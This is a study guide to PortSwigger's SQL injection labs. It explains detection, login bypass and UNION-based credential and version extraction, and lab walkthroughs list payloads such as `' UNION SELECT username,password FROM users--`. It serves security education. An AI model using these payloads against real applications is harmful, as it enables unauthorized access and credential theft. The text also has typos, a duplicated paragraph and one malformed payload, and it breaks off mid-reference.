# SQL Injection — PortSwigger Web Security Academy

[🇮🇩 Read in Bahasa Indonesia](sql-injection-id.md)

﷽

## What is that?

![sql-injection](images/overview/sql-injection.png)

This learning path introduces SQL injection (SQLi), a critical web vulnerability. You'll learn how to detect and exploit SQLi to uncover hidden data and manipulate application behavior, as well as essential techniques to secure applications against SQLi attacks.

## What is SQL injection (SQLi)?

SQL injection (SQLi) is a web security vulnerability that allows an attacker to interfere with the queries that an application makes to its database. This can allow an attacker to view data that they are not normally able to retrieve. This might include data that belongs to other users, or any other data that the application can access. In many cases, an attacker can modify or delete this data, causing persistent changes to the application's content or behavior.

In some situasions, an attacker can escalate a SQL injection attack to compromise the underlying server or other back-end infrastructure. It can also enable them to perform denial-of-service attacks.

## What is the impact of a successful SQL injection attack?

A successfull SQL injection attack can result in unauthorized access to sensitive data, such as:

- Password.
- Credit card details.
- Personal user information.

>Notes: SQL injection attack have been used in many high-profile data breaches over the years. These have caused reputational damage and regulatory fines. In some cases, an attacker can obtain a persistent backdoor into an organization's systems, leanding to a long-term compromise that can go unnoticed for an extended period.

## How to detect SQL injection vulnerabilities

You can detect SQL injection manually using a systematic set of tests against every entry point in the application. To do this, you would typically submit:

- The single quote `'` and look for errors or other anomalies
- Some SQL-specific syntax that evaluates to the base (original) value of the entry point, and to a different value, and look for systematic diffrences in the application responses.
- Boolean conditions such as `OR 1=1` and `OR 1=2`, and look for differences in the application's responses.
- Payloads designed to trigger time delays when executed within a SQL query, and look for differences in the time taken to respond.
- OAST payloads designed to trigger an out-of-band network interaction when executed within a SQL query, and monitor any resulting interactions.

>Notes: Alternatively, you can find majority of SQL Injection vulnerabilities quickly and reliably using Burp Scanner (Burpsuite).

### SQL injection in different parts of the query

Most SQL injection vulnerabilities occur within the `WHERE` clause of a `SELECT` query. Most experienced testers are familiar with this type of SQL injection.

However, SQL injection vulnerabilities can occur at any location within the query, and within different query types. Some other common locations where SQL injection arises are:

- In `UPDATE` statments, within the updated values or the `WHERE` clause.
- In `INSERT` statments, within the inserted values.
- In `SELECT` statments, within the table or column name.
- In `SELECT` statments, within the `ORDER BY` clause.

## Retrieving hidden data

Imagine a shopping application that displays products in diffrent categories. When the user clicks on the *Gifts* category, their browser request the URL:

```url
https://insecure-website.com/products?category=Gifts
```

This causes the application to make a SQL query to retrieve details of the relevant products from the database:

```SQL
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

This SQL query asks the database to return:

- all details `(*)`
- from the `products` table
- where the category is `Gifts`
- and `released` is `1`

>Notes: The restriction `released = 1` is being used to hide products that are not released. We could assume for unreleased products, `released = 0`.

### Retrieving hidden data - Continued

The application doest' implement any defenses against SQL injection attacks. This means an attacker can construct the following attack, for example:

```url
https://insecure-website.com/products?category=Gifts'--
```
This results in the SQL query:

```SQL
SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1
```
Crucially, note that `--` is a comment indicator in SQL. This means that the rest of the query is interpreted as a comment, effectively removing it. In this example, this means the query no longer includes `AND released = 1`. As a result, all products are displayed, including those that are not yet released.

You can use a similar attack to cause the application to display all the products in any category, including categories that they don't know about:

```url
https://insecure-website.com/products?category=Gifts'+OR+1=1--
```
This results in the SQL Query:

```SQL
SELECT * FROM products WHERE category = 'Gifts'+OR+1=1--' AND released = 1
```
The modified query returns all items where either the `category` is `Gifts`, or `1` is equal to `1`. As `1=1` is always true, the query returns all items.

>Warning: Take care when injecting condition `OR 1=1` into a SQL query. Even if it appears to be harmless in the context you're injecting into, it's common for applications to use data from a single request in mutiple different queries. If you condition reaches an `UPDATE` or `DELETE` statment, for example, it can result in an accidental loss of data.

#### Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

This lab contains a SQL injection vulnerability in the product category filter. When the user selects a category, the application carries out a SQL query like the following:

```SQL
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```
<details>
<summary>Lab details, screenshots & walkthrough 0.1</summary>

To solve the lab, perform a SQL injection attack that causes the application to display one or more unreleased products.

**Screenshots:**

![Lab: SQL injection in WHERE clause — Open labs](images/lab-0.1-retrieving-hidden-data/access-lab-0.1.png)

![Burp — Parameters Lifestyle](images/lab-0.1-retrieving-hidden-data/parameter-Lifestyles-0.1.png)

![Repeater — single quote `Lifestyle'` causes 500 error](images/lab-0.1-retrieving-hidden-data/01-error-single-quote.png)

![Repeater — comment out rest with `Lifestyle'--` returns 200 OK](images/lab-0.1-retrieving-hidden-data/02-comment-out-rest.png)

![Repeater — false condition `Lifestyle'+OR+1=0--` returns only Lifestyle products](images/lab-0.1-retrieving-hidden-data/03-or-1-0-false-condition.png)

![Repeater — true condition `Lifestyle'+OR+1=1--` returns all products](images/lab-0.1-retrieving-hidden-data/04-or-1-1-all-products.png)

![Lab solved — "Congratulations, you solved the lab!"](images/lab-0.1-retrieving-hidden-data/05-lab-solved.png)

##### Tutorial

1. Open the lab and intercept the category request (`GET /filter?category=Lifestyle`), then send it to **Repeater**.
2. `category=Lifestyle'` → `500 Internal Server Error` (the single quote breaks the SQL query).
3. `category=Lifestyle'--` → `200 OK` (the `--` comments out the rest of the query, including `AND released = 1`).
4. `category=Lifestyle'+OR+1=0--` → `200 OK` but only `Lifestyle` products are returned (`1=0` is false, so the `OR` adds nothing).
5. `category=Lifestyle'+OR+1=1--` → `200 OK` and returns **all** products, including unreleased ones (`1=1` is always true) — **lab solved**.

##### Reference

<details>
<summary>1. From SQL Injection to Retrieve Hidden Data! — Intigriti</summary>

Platform: YouTube
Topic: SQL Injection — Retrieving Hidden Data
Video: https://www.youtube.com/watch?v=alTceRdSxS0
Purpose: Understand how SQL injection can be used to retrieve data hidden by an application's query conditions.

</details>

<details>
<summary>2. SQL Injection Lab #1 — Rana Khalil</summary>

Topic: SQL Injection Vulnerability in WHERE Clause Allowing Retrieval of Hidden Data
Video: https://www.youtube.com/watch?v=X1X1UdaC_90&t=1s
Purpose: Learn the practical workflow for identifying and understanding SQL injection in a WHERE clause.

</details>

<details>
<summary>3. SQL Injection Vulnerability in WHERE Clause — BlackArch/Burp by z3nsh3ll</summary>

Topic: SQL Injection — Retrieving Hidden Data
Video: https://www.youtube.com/watch?v=jTHz9Rz7oAo
Purpose: Review a practical demonstration involving SQL injection testing with Burp Suite.

</details>

<details>
<summary>4. SQL Injection — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=U1tfxVGLPAs&t=1s
Purpose: Additional reference for learning about SQL injection and its practical application.

</details>

</details>

## Subverting application logic

Imagine an application that lets users log in with a username and password. If a user submits the username `wiener` and the password `bluecheese`, the application checks the credentials by performing the following SQL query:

```SQL
SELECT * FROM users WHERE username = 'wiener' AND password = 'bluecheese'
```
if the query returns the details of a user, then the login is successful. Otherwise, it is rejected.

In this case, an attacker can log in as any user without the need for a password. They can do this using the SQL comment sequence `--` to remove the password check from `WHERE` clause of the query. For example, submiting the username `administrator'--` and a blank password results in the following the query:

```SQL
SELECT * FROM users WHERE username = 'administrator'--' AND password = ''
```
This query returns the user whose `username` is `administrator` and successfully logs the attacker in as that user.

#### Lab: SQL injection vulnerability allowing login bypass

To solve the lab, perform a SQL injection attack that logs in to the application as the `administrator` user.

<details>
<summary>Lab details, screenshots & walkthrough 0.2</summary>

This lab contains a SQL Injection vulnerability in the login function. 

**Screenshots:**

![Lab: SQL injection login bypass — Open labs](images/lab-0.2-login-bypass/access-lab-0.2.png)

![Login — My account page](images/lab-0.2-login-bypass/go-my-account-and-login-0.2.png)

![Burp — send login to Repeater](images/lab-0.2-login-bypass/repeater-0.2.png)

![Repeater — administrator' causes 500](images/lab-0.2-login-bypass/error-0.2.png)

![Intercept — forward administrator'--](images/lab-0.2-login-bypass/forward-0.2.png)

![My Account — logged in as administrator](images/lab-0.2-login-bypass/my-account-get-login-administrator-0.2.png)

##### Tutorial

1. Intercept the login request and send it to **Repeater**.
2. `username=administrator'` → `500` error.
3. Forward the request with `username=administrator'--`.
4. Logged in as `administrator` — **lab solved**.

##### Reference

<details>
<summary>5. SQL Injection: Bypassing Login Authentication | PortSwigger (OLD) — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=4FGkpyYYfCs&t=1s
Purpose: In this episode, we take SQL injection beyond data extraction and use it to bypass authentication entirely. By intercepting a login request in Burp Suite and manipulating the username field, we get logged in as the administrator account — without ever knowing, or needing, the correct password.

</details>

<details>
<summary>6. SQL Injection - Lab #2 SQL injection vulnerability allowing login bypass — Rana Khalil</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=ML3aGaloczI&t=1s
Purpose: In this video, we cover lab #2 in the SQL injection track of the Web Security Academy. This lab contains a SQL injection vulnerability in the login function. To solve the lab, we perform a SQL injection attack that bypasses authentication and allows us to log into the application as the administrator user.
</details>

<details>
<summary> 7.SQL Injection Vulnerability Allowing Login Bypass — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=mS0A9e_oy8A&t=1s
Purpose: In this video we solve the Burp suite academy lab entitled 'SQL injection vulnerability allowing login bypass'
</details>

</details>

## SQL injection UNION attacks

When an application is vulnerable to SQL injection, and the results of the query are returned within the application's responses, you can use the `UNION` keyword to retrieve data from other tables within the database. This is commonly known as a SQL injection UNION Attack.

The `UNION` keyword enables you to execute one or more additional `SELECT` queries and append the results to the original query. For example:

```SQL
SELECT a, b FROM table1 UNION SELECT c, d FROM table2
```
This SQL query returns a single results set with two columns, containing values from columns `a` and `b` in `table1` and columns `c` and `d` in `table2`.

### SQL injection UNION attacks - Continued

For a `UNION` query to work, two key requirements must be met:

- The individual queries must return the same number of columns.
- The data types in each column must be compatible between the individual queries.

To carry out a SQL injection UNION attack, make sure that your attack meets these two requirements. This normally involves finding out:

- How many columns are being returned from the original query.
- Which columns returned from the original query are of a suitable data type to hold the results from the injected query.

### Determining the number of columns required

When you perform a SQL injection UNION attack, there are two effective methods to determine how many columns are being returned from the original query.

One method involves injectiong a series of `ORDER BY` clauses and incrementing the specified column index until an error occurs. For example, if the injection poin is a quoted string within the `WHERE` clause of the original query, you would submit:

```SQL
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
etc.
```
This series of payload modifies the original query to order the results by different columns in the result set. The column in an `ORDER BY` clause can be specified by its index, so you don't need to know the names of any columns in the result set, the database returns an error, such as:

```SQL
The ORDER BY position number 3 is out of range of the number of items in the select list.
```
The application might actually return the database error in its HTTP response, but it may also issue a generic error response. In other cases, it may simply return no results at all. Either way, as long you can detect some difference in the response, you can infer how many columns are being returned from the query.

#### Determining the number of columns required - Continued

The second method involves submitting a series of `UNION SELECT` payloads specifying a different number of null values:

```SQL
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
etc.
```
If the number of nulls does not match the number of columns, the database returns an error, such as:

```SQL
All queries combined using a UNION, INTERSECT or EXCEPT operator must have an equal number of expressions in their target lists.
```
We use `NULL` as the values returned from the injected `SELECT` query because the data types in each column must be compatible between the original and the injected queries. `NULL` is convertible to every common data type, so it maximizes the chance that the payload will succeed when the column count is correct.

As with the `ORDER BY` technique, the application might actually return the database error in its HTTP response, but may return a generic error or simply return no results. When the number of nulls matches the number of columns, the database returns an additional row in the result set, containing null values in each column. The effect on the HTTP response depends on the application's code. If you are lucky, you will see some additional content within response, such as an extra row on an HTML table. Otherwise, the null values might trigger a different error, such as a `NullPointerException`. In the worst case, the response might look the same as a response caused by an incorrect number of nulls. This would make this method ineffective.

##### Lab: SQL injection UNION attack, determining the number of columns returned by the query

This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables. The first step of such an attack is to determine the number of columns that are being returned by the query. You will then use this technique in subsesquent labs to construct the full attack.

<details>
<summary>Lab details, screenshots & walkthrough 0.3</summary>

To solve the lab, determine the number of columns returned by the query by performing a SQL injection UNION attack that returns an additional row containing null values.

**Screenshots:**

![Lab: UNION determining column count — not solved](images/lab-0.3-union-column-count/access-lab-0.3.png)

![Shop — Pets category search](images/lab-0.3-union-column-count/go-to-search-parameter-Pets-0.3.png)

![Burp — intercept Pets request](images/lab-0.3-union-column-count/intercept-0.3.png)

![Repeater — single quote error](images/lab-0.3-union-column-count/error-0.3.png)

![Repeater — comment with --](images/lab-0.3-union-column-count/comments-0.3.png)

![Repeater — ORDER BY 1 (200)](images/lab-0.3-union-column-count/ORDER-BY-1-0.3.png)

![Repeater — ORDER BY 2 (200)](images/lab-0.3-union-column-count/ORDER-BY-2-0.3.png)

![Repeater — ORDER BY 3 (200)](images/lab-0.3-union-column-count/ORDER-BY-3-0.3.png)

![Repeater — ORDER BY 4 (error)](images/lab-0.3-union-column-count/Error-in-ORDER-BY-4-0.3.png)

![Repeater — three columns confirmed](images/lab-0.3-union-column-count/ORDER-BY-give-a-detected-select-table-in-3-0.3.png)

![Repeater — UNION SELECT with +NULL](images/lab-0.3-union-column-count/add-+-repersentation-0.3.png)

![Repeater — UNION SELECT NULL,NULL,NULL](images/lab-0.3-union-column-count/change-NULL-0.3.png)

![Repeater — UNION accepted (200)](images/lab-0.3-union-column-count/success-0.3.png)

##### Tutorial

1. Send the `category=Pets` request to **Repeater**.
2. `category='` → error; `category='--` → `200`.
3. Column count with `ORDER BY`:
   ```sql
   category=' ORDER BY 1--    → 200
   category=' ORDER BY 2--    → 200
   category=' ORDER BY 3--    → 200
   category=' ORDER BY 4--    → 500 (three columns)
   ```
4. `category=' UNION SELECT 1,2,3--` → `500`.
5. `category=' UNION SELECT NULL,+NULL,+NULL--` → `200` — **lab solved**.

##### Reference

<details>
<summary>8. SQL Injection - Lab #3 SQLI UNION attack determining the number of columns returned by query — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=umXGHbEyW5I
Purpose: This lab contains a SQL injection vulnerability in the product filter category field. This vulnerability can be exploited using a UNION attack to retrieve data from other tables. To solve the lab, we perform a SQL injection attack that determines the number of columns that are being returned by the query.This is the first step of a SQL injection UNION attack. We'll use this technique in subsequent labs to construct the full attack.

</details>

<details>
<summary> 9. SQL UNION Attack - Determining the Number of Columns Returned by Query — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=mS0A9e_oy8A&t=1s
Purpose: This lab was provided by the burp suite web security academy for learning SQL injection union injection attacks. The task is 'determining the number of columns returned by the query'. 
</details>

</details>

#### Database-specific syntax

On Oracle, every `SELECT` query must use the `FROM` keyword and specify a valid table. There is a built-in table on Oracle called `dual` which can be used for this purpose. So the injected queries on Oracle would need to look like:

```SQL
' UNION SELECT NULL FROM DUAL--
```
The payloads described the double-dash comment sequence `--` to comment out the remainder of the original query following the injection point. On MySQL, the double-dash sequence must be followed by a space. Alternatively, the hash character `#` can be used identify a comment

>Notes: For more details of database-specific syntax, see the [SQL Injection cheatsheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

### Finding columns with a useful data type

A SQL injection UNION attack enables you to retrieve the results from an injected query. The interesting data that you want to retrieve is normally in string form. This means you need to find one or more columns in the original query results whose data type is, or is compatible with, string data.

After you determine the number of required columns, you can probe each column to test whether it can hold string data. You can submit a series of `UNION SELECT` payloads that place a string value into each column in turn. For example, if the query returns four columns, you would submit:

```SQL
' UNION SELECT 'a',NULL,NULL,NULL--
' UNION SELECT NULL,'a',NULL,NULL--
' UNION SELECT NULL,NULL,'a',NULL--
' UNION SELECT NULL,NULL,NULL,'a'--
```
If the column data type is not compatible with string data, the injected query will cause a database error, such as:

```SQL
Conversion failed when converting the varchar value 'a' to data type int.
```
If an error does not occur, and the application's response contains some additional content including the injected string value, then the relevant column is suitable for retrieving string data.

##### Lab: SQL injection UNION attack, finding a column containing text

This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables. To construct such an attack, you first need to determine the number of columns returned by the query. You can do this using a technique you learned in a previous lab. The next step is to identify a column that is compatible with string data.

<details>
<summary>Lab details, screenshots & walkthrough 0.4</summary>

The lab will provide a random value that you need to make appear within the query results. To solve the lab, perform a SQL injection UNION attack that returns an additional row containing the value provided. This technique helps you determine which columns are compatible with string data.

**Screenshots:**

![Lab: UNION finding a text column — not solved](images/lab-0.4-union-text-column/access-lab-0.4.png)

![Shop — Gifts category](images/lab-0.4-union-text-column/Open-Gifts-parameter-0.4.png)

![Burp — intercept and Repeater](images/lab-0.4-union-text-column/intercept-and-repeater-0.4.png)

![Repeater — single quote error](images/lab-0.4-union-text-column/error-0.4.png)

![Repeater — comment with --](images/lab-0.4-union-text-column/comments-0.4.png)

![Repeater — ORDER BY 1](images/lab-0.4-union-text-column/ORDER-BY-1-0.4.png)

![Repeater — ORDER BY 2](images/lab-0.4-union-text-column/ORDER-BY-2-0.4.png)

![Repeater — ORDER BY 3](images/lab-0.4-union-text-column/ORDER-BY-3-0.4.png)

![Repeater — ORDER BY 4 error](images/lab-0.4-union-text-column/Error-in-ORDER-BY-4-0.4.png)

![Repeater — UNION SELECT NULL,NULL,NULL](images/lab-0.4-union-text-column/change-NULL-0.4.png)

![Lab solved — 'AAAA' reflected](images/lab-0.4-union-text-column/response-success-0.4.png)

##### Tutorial

1. Send the `category=Gifts` request to **Repeater**.
2. `category=Gifts'--` → `200`.
3. `category=Gifts' ORDER BY 4--` → error (three columns).
4. `category=Gifts' UNION SELECT NULL,NULL,NULL--` → `200`.
5. `category=Gifts' UNION SELECT NULL,'AAAA',NULL--` → `'AAAA'` reflected — **lab solved**.

##### Reference

<details>
<summary>10. SQL Injection - Lab #4 SQL injection UNION attack, finding a column containing text — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=SGBTC5D7DTs
Purpose: This lab contains an SQL injection vulnerability in the product category filter. To solve the lab, we perform a SQL injection attack that returns an additional row containing the value provided. This technique helps us determine which columns are compatible with string data.

</details>

<details>
<summary> 11. 
SQL Union Attack - Finding a Column Containing Text — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=itECw0Yn8tQ
Purpose: This lab was provided by the Burp Web Security Academy. We solve the challenge 'finding a column containing text'
</details>

</details>

### Using a SQL injection UNION attack to retrieve interesting data

When you have determined the number of columns returned by the original query and found which columns can hold string data, you are in a position to retrieve interesting data.

Suppose that:

- The original query returns two columns, both of which can hold string data.
- The injection point is a quoted string within the `WHERE` clause.
- The database contains a table called `users` with the columns `username` and `password`

In this example, you can retrieve the contents of the `users` table by submitting the input:

```sql
' UNION SELECT username, password FROM users--
```
In order to perform this attack, you need to know that there is a table called `users` with two columns called `username` and `password`. Without this information, you would have to guess the names of tables and columns. All modern databases provide ways to examine the database structure, and determine what tables and columns they contain.

##### Lab: SQL injection UNION attack, retrieving data from other tables

This lab contains a SQL Injection vulnerabillity in the product category filter. The results from the query are returned in the application's response, so you can use a UNION attack t retrieve data from other tables. To construct such an attack, you need to combine some of techniques you learned in previous labs.

<details>
<summary>Lab details, screenshots & walkthrough 0.5</summary>

The database contains a different table called `users`, with columns called `username` and `password`.

To solve the lab, perform a SQL injection UNION attack that retrieves all usernames and passwords, and use the information to log in as the `administrator` user.

**Screenshots:**

![Lab: UNION retrieving data from other tables — not solved](images/lab-0.5-union-retrieve-data/access-lab-0.5.png)

![Shop — Gifts category](images/lab-0.5-union-retrieve-data/Open-Gifts-parameter-0.5.png)

![Burp — intercept and Repeater](images/lab-0.5-union-retrieve-data/intercept-and-repeater-0.5.png)

![Repeater — single quote error](images/lab-0.5-union-retrieve-data/error-0.5.png)

![Repeater — comment with --](images/lab-0.5-union-retrieve-data/comments-0.5.png)

![Repeater — ORDER BY 1](images/lab-0.5-union-retrieve-data/ORDER-BY-1-0.5.png)

![Repeater — ORDER BY 2](images/lab-0.5-union-retrieve-data/ORDER-BY-2-0.5.png)

![Repeater — ORDER BY 3 error](images/lab-0.5-union-retrieve-data/error-in-ORDER-BY-3-0.5.png)

![Repeater — UNION SELECT NULL,NULL](images/lab-0.5-union-retrieve-data/change-NULL-0.5.png)

![Repeater — UNION SELECT 'a','b'](images/lab-0.5-union-retrieve-data/change-tables-input-string-0.5.png)

![Repeater — UNION SELECT username,password](images/lab-0.5-union-retrieve-data/statments-username-password-0.5.png)

![Burp — open response](images/lab-0.5-union-retrieve-data/open-respone-0.5.png)

![Burp — copy response URL](images/lab-0.5-union-retrieve-data/copy-paste-url-0.5.png)

![Shop — leaked username,password](images/lab-0.5-union-retrieve-data/leak-0.5.png)

![Login — administrator](images/lab-0.5-union-retrieve-data/login-0.5.png)

![Lab solved — logged in as administrator](images/lab-0.5-union-retrieve-data/success-login-0.5.png)

##### Tutorial

1. Send the `category=Gifts` request to **Repeater**.
2. `category=Gifts'--` → `200`; `category=Gifts' ORDER BY 3--` → error (two columns).
3. `category=Gifts' UNION SELECT NULL,NULL--` and `...UNION SELECT 'A','B'--` → `200`.
4. `category=Gifts' UNION SELECT username,password from users--` → leaks credentials.
5. Log in as `administrator` — **lab solved**.

##### Reference

<details>
<summary> 12. UNION SQL Injection to Extract Data From Other Tables! — Intigriti</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=PLa_oQtMl1U
Purpose: In this video, we are going to have a look at a UNION SELECT query to extract data from another database table. 
</details>

<details>
<summary>13. SQL Injection - Lab #5 SQL injection UNION attack, retrieving data from other tables — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=6Dsj5SqR944
Purpose: This lab contains a SQL injection vulnerability in the product category field. To solve the lab, we perform a UNION based SQL injection attack that retrieves the usernames and passwords of the users of the application.

</details>

<details>
<summary> 14. SQL Union Attack Retrieving Data From Other Tables — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=ushDHoJbwEc
Purpose: In this video we solve the Burp Suite Web Academy lab - "SQL Union Attack Retrieving Data From Other Tables"
</details>

</details>

### Retrieving multiple values within a single column

In some cases the query in the previous example may only return a single column.

You can retrieve multiple values together within this single column by concatenating the values together. You can include a separator to let you distinguish the combined values. For example, on Oracle you could submit the input:

```sql
` UNION SELECT username || '~' || password FROM users--
```
This uses the double-pipe sequence `||` which is a string concatenation operator on Oracle. The injected query concatenates together the values of the `username` and `password` fields, separated by the `~` character.

The results from the query contain all the usernames and passwords, for example:

```
administrator~s3cure
wiener~peter
carlos~montoya
```
>Notes: Different databases use different syntax to perform string concatenation. For more details, see the [SQL injection cheatsheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

##### Lab: SQL injection UNION attack, retrieving multiple values in a single column

This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response so you can use a UNION attack to retrieve data from other tables.

<details>
<summary>Lab details, screenshots & walkthrough 0.6</summary>

The database cibtaubs a different table called `users`, with columns called `username` and `password`.

To solve the lab, perform a SQL injection UNION attack that retrieves all usernames and passwords, and use the information to log in as the `administrator` user.

>Note: You can find some useful payloads on our [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: UNION retrieving multiple values in one column — not solved](images/lab-0.6-union-multiple-values/access-lab-0.6.png)

![Shop — Pets category](images/lab-0.6-union-multiple-values/Open-Pets-parameter-0.6.png)

![Burp — intercept and Repeater](images/lab-0.6-union-multiple-values/intercept-and-repeater-0.6.png)

![Repeater — single quote error](images/lab-0.6-union-multiple-values/error-0.6.png)

![Repeater — comment with --](images/lab-0.6-union-multiple-values/comments-0.6.png)

![Repeater — ORDER BY 1](images/lab-0.6-union-multiple-values/ORDER-BY-1-0.6.png)

![Repeater — ORDER BY 2](images/lab-0.6-union-multiple-values/ORDER-BY-2-0.6.png)

![Repeater — ORDER BY 3 error](images/lab-0.6-union-multiple-values/error-in-ORDER-BY-3-0.6.png)

![Repeater — UNION 'A','B' error](images/lab-0.6-union-multiple-values/error-change-tables-input-string-0.6.png)

![Repeater — UNION NULL,NULL](images/lab-0.6-union-multiple-values/success-change-tables-input-null-0.6.png)

![Repeater — UNION NULL,'B'](images/lab-0.6-union-multiple-values/success-change-tables-input-string-b-0.6.png)

![Cheat sheet — string concatenation](images/lab-0.6-union-multiple-values/portswigger-string-concatenation-reference-0.6.png)

![Reference — SQL concatenation syntax](images/lab-0.6-union-multiple-values/opsgrep-string-concatenation-references-0.6.png)

![Repeater — UNION username,password error](images/lab-0.6-union-multiple-values/union-select-statments-error-0.6.png)

![Repeater — single | error](images/lab-0.6-union-multiple-values/error-input-|-string-concatenation-0.6.png)

![Repeater — || concatenation works](images/lab-0.6-union-multiple-values/success-spawn-users-password-input-||-string-concatenation-0.6.png)

![Repeater — ||| error](images/lab-0.6-union-multiple-values/error-input-|||-string-concatenation-0.6.png)

![Repeater — |||| error](images/lab-0.6-union-multiple-values/error-input-||||-string-concatenation-0.6.png)

![Repeater — ||''|| works](images/lab-0.6-union-multiple-values/success-spawn-users-password-input-||''||-string-concatenation-0.6.png)

![Repeater — ||'_'|| separator](images/lab-0.6-union-multiple-values/success-spawn-users-password-input-||'_'||-string-concatenation-0.6.png)

![Repeater — ||'+'|| separator](images/lab-0.6-union-multiple-values/success-spawn-users-password-input-||'+'||-string-concatenation-0.6.png)

![Repeater — ||'~'|| separator](images/lab-0.6-union-multiple-values/success-spawn-users-password-input-||'~'||-string-concatenation-0.6.png)

![Login — administrator](images/lab-0.6-union-multiple-values/login-0.6.png)

![Lab solved — logged in as administrator](images/lab-0.6-union-multiple-values/success-login-0.6.png)

##### Tutorial

1. Send the `category=Pets` request to **Repeater**.
2. `category=Pets' ORDER BY 3--` → error (two columns).
3. `category=Pets' UNION SELECT NULL,'B'--` → `200` (second column holds text).
4. `category=Pets' UNION SELECT NULL,username||password from users--` → `200`.
5. Add a separator: `category=Pets' UNION SELECT NULL,username||'_'||password from users--`.
6. Log in as `administrator` — **lab solved**.

##### Reference

<details>
<summary> 15. SQL Injection UNION Attack: Retrieving Multiple Values in a Single Column | PortSwigger Lab — Michael Sommer</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=b5spqjjsxnw
Purpose: In this video we solve the PortSwigger Web Security Academy lab "SQL injection UNION attack, retrieving multiple values in a single column" – a UNION attack where the query only gives us one usable text column, but we want two pieces of data out of it.
</details>

<details>
<summary>16. SQL Injection - Lab #6 SQL injection UNION attack, retrieving multiple values in a single column — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=yRVYoqR9vrI
Purpose: In this video, we cover Lab #6 in the SQL injection track of the Web Security Academy. This lab contains a SQL injection vulnerability in the product category field. To solve the lab, we perform a UNION based SQL injection attack that retrieves the usernames and passwords of the users of the application in a single column.

</details>

<details>
<summary> 17. SQL Retrieving Multiple Values in Single Column - String Concatenation in SQL — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=lu_8CT0JwZs
Purpose: In this video we solve the Burp Suite Web Academy Lab 'SQL Injection Union Attack - Retrieving Multiple Values in a Single Column'.
</details>

</details>

To exploit SQL injection vulnerabilities, it's often necessary to find information about the database. This includes:

- The type and version of the database software.
- The tables and columns that the database contains.

### Examining the database in SQL injection attacks

To exploit SQL injection vulnerabilities, it's often necessary to find information about the database. This includes:

- The type and version of the database software.
- The tables and columns that the database contains.

#### Querying the database type and version

You can potentially identify both the database type and version by injecting provider-specific queries to see if one works

The following are some queries determine the database version for some popular database types:

| Database Type | Query |
| --- | --- |
| Microsoft SQL Server | `SELECT @@version` |
| MySQL | `SELECT @@version` |
| Oracle | `SELECT * FROM v$version` |
| PostgreSQL | `SELECT version()` |

For example, you could use a `UNION` attack with the following input:
```sql
' UNION SELECT @@version--
```
This might return the following output. In this case, you can confirm that the database is Microsoft SQL Server and see the version used:
```txt
Microsoft SQL Server 2016 (SP2) (KB4052908) - 13.0.5026.0 (X64)
Mar 18 2018 09:11:49
Copyright (c) Microsoft Corporation
Standard Edition (64-bit) on Windows Server 2016 Standard 10.0 <X64> (Build 14393: ) (Hypervisor)
```

##### Lab: SQL injection attack, querying the database type and version on MySQL and Microsoft

This lab contains a SQL injection vulnerability in the product category filter. You can use a UNION attack to retrieve the results from an injected query.

<details>
<summary>Lab details, screenshots & walkthrough 0.7</summary>

To solve the lab, display the database version string.

>Note: You can find some useful payloads on our [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: querying database type and version — not solved](images/lab-0.7-database-version/open-labs-0.7.png)

![Shop — Gifts category](images/lab-0.7-database-version/gift-parameter-0.7.png)

![Burp — HTTP history to Repeater](images/lab-0.7-database-version/http-history-to-repeater-0.7.png)

![Repeater — single quote error](images/lab-0.7-database-version/error-0.7.png)

![Repeater — comment error](images/lab-0.7-database-version/error-comment-0.7.png)

![Repeater — comment --+ works](images/lab-0.7-database-version/success-comment-0.7.png)

![Repeater — ORDER BY 1](images/lab-0.7-database-version/order-by-1-0.7.png)

![Repeater — ORDER BY 2](images/lab-0.7-database-version/order-by-2-0.7.png)

![Repeater — ORDER BY 3 error](images/lab-0.7-database-version/error-order-by-3.0.7.png)

![Repeater — UNION SELECT NULL,NULL](images/lab-0.7-database-version/give-union-select-null-null-0.7.png)

![Repeater — UNION 'VULN','VULN'](images/lab-0.7-database-version/input-string-vuln-0.7.png)

![Cheat sheet — database version queries](images/lab-0.7-database-version/cheatsheet-0.7.png)

![Repeater — UNION SELECT @@version](images/lab-0.7-database-version/check-version-0.7.png)

##### Tutorial

1. Send the `category=Gifts` request to **Repeater**.
2. `category=Gifts'--+` → `200`; `category=Gifts' ORDER BY 3--+` → error (two columns).
3. `category=Gifts' UNION SELECT NULL,NULL--+` → `200`.
4. `category=Gifts' UNION SELECT @@version,'VULN'--+` → version string displayed — **lab solved**.

##### Reference

<details>
<summary> 18. SQL Injection: Querying the Database Type and Version on MySQL and Microsoft | PortSwigger Lab — Michael Sommer</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=7afmKPDaZtw
